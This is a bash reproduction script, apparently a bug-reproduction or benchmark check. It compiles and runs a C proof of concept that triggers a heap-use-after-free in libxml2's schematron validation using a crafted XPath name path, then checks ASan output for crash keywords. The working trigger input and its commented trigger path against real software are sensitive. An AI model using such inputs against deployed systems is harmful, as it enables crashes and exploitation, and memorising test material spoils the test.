#!/bin/bash

export CC="clang"
export CXX="clang++"
export CFLAGS="-g -O0 -Wno-everything -fsanitize=address"
export CXXFLAGS="-g -O0 -Wno-everything -fsanitize=address"
export LDFLAGS="-fsanitize=address"
export CFLAGS="-DFUZZING_BUILD_MODE_UNSAFE_FOR_PRODUCTION $CFLAGS"

cat <<EOF > poc.c
#include <stdio.h>
#include <string.h>
#include <libxml/parser.h>
#include <libxml/schematron.h>

// PoC to reproduce the heap-use-after-free in libxml2 schematron
int main() {
    const char* schema_xml = 
        "<sch:schema xmlns:sch=\"http://purl.oclc.org/dsdl/schematron\">"
        "<sch:pattern id=\"\">"
        "<sch:rule context=\"boo0\">"
        "<sch:report test=\"not(0)\">"
        "<sch:name path=\"&#9;e|namespace::*|e\"/>"
        "</sch:report>"
        "<sch:report test=\"0\"></sch:report>"
        "</sch:rule>"
        "</sch:pattern>"
        "</sch:schema>";

    // Real instance document from schematron6.txt
    const char* instance_xml = 
        "<librar0>"
        "<boo0 t=\"\">"
        "<author></author>"
        "</boo0>"
        "<ins></ins>"
        "</librar0>";

    xmlInitParser();
    
    // Parse schema
    xmlDocPtr schemaDoc = xmlReadMemory(schema_xml, strlen(schema_xml), "schema.xml", NULL, 
                                       XML_PARSE_NOENT | XML_PARSE_NONET);
    if (!schemaDoc) {
        printf("Failed to parse schema\n");
        return 1;
    }

    // Create schematron parser context
    xmlSchematronParserCtxtPtr parserCtxt = xmlSchematronNewDocParserCtxt(schemaDoc);
    if (!parserCtxt) {
        printf("Failed to create parser context\n");
        xmlFreeDoc(schemaDoc);
        return 1;
    }

    // Parse schematron schema
    xmlSchematronPtr schema = xmlSchematronParse(parserCtxt);
    if (!schema) {
        printf("Failed to parse schematron\n");
        xmlSchematronFreeParserCtxt(parserCtxt);
        xmlFreeDoc(schemaDoc);
        return 1;
    }

    // Parse instance document
    xmlDocPtr instanceDoc = xmlReadMemory(instance_xml, strlen(instance_xml), "instance.xml", NULL,
                                         XML_PARSE_NOENT | XML_PARSE_NONET);
    if (!instanceDoc) {
        printf("Failed to parse instance\n");
        xmlSchematronFree(schema);
        xmlSchematronFreeParserCtxt(parserCtxt);
        xmlFreeDoc(schemaDoc);
        return 1;
    }

    // Create validation context
    xmlSchematronValidCtxtPtr validCtxt = xmlSchematronNewValidCtxt(schema, 0);
    if (!validCtxt) {
        printf("Failed to create validation context\n");
        xmlFreeDoc(instanceDoc);
        xmlSchematronFree(schema);
        xmlSchematronFreeParserCtxt(parserCtxt);
        xmlFreeDoc(schemaDoc);
        return 1;
    }
    
    // This should trigger the heap-use-after-free:
    // 1. Rule context "boo0" matches the <boo0> element
    // 2. test="not(0)" evaluates to true (not(false) = true)
    // 3. Report is triggered and xmlSchematronFormatReport is called
    // 4. Processing <sch:name path="&#9;e|namespace::*|e"/> calls xmlSchematronGetNode
    // 5. The complex XPath creates a nodeset that gets freed immediately
    // 6. Access to returned node->ns causes heap-use-after-free
    int result = xmlSchematronValidateDoc(validCtxt, instanceDoc);
    printf("Validation completed - result: %d\n", result);

    // Cleanup
    xmlSchematronFreeValidCtxt(validCtxt);
    xmlFreeDoc(instanceDoc);
    xmlSchematronFree(schema);
    xmlSchematronFreeParserCtxt(parserCtxt);
    xmlFreeDoc(schemaDoc);
    xmlCleanupParser();

    return 0;
}
EOF

if [ ! -z "${CC:-}" ]; then
    $CC $CFLAGS -I./install/include/libxml2 -L./install/lib -Wl,-rpath=$PWD/install/lib -lxml2 -lz -llzma -lm -o poc poc.c || exit
fi

CRASH_KEYWORDS=(
  "AddressSanitizer"
  "Segmentation fault"
  "(core dumped)"
)
logfile=$(mktemp)

export ASAN_OPTIONS=detect_leaks=1
./poc $1 2>&1 | tee -a "$logfile"
status=${PIPESTATUS[0]}

# 126 and 127: the program is missing or cannot start. Up to 192: a signal ended
# it, such as an abort or a memory kill. None of them shows that the bug is gone.
if [ "$status" -ge 126 ] && [ "$status" -le 192 ]; then
  exit "$status"
fi

for kw in "${CRASH_KEYWORDS[@]}"; do
  if grep -q "$kw" "$logfile"; then
    exit 1
  fi
done

exit 0
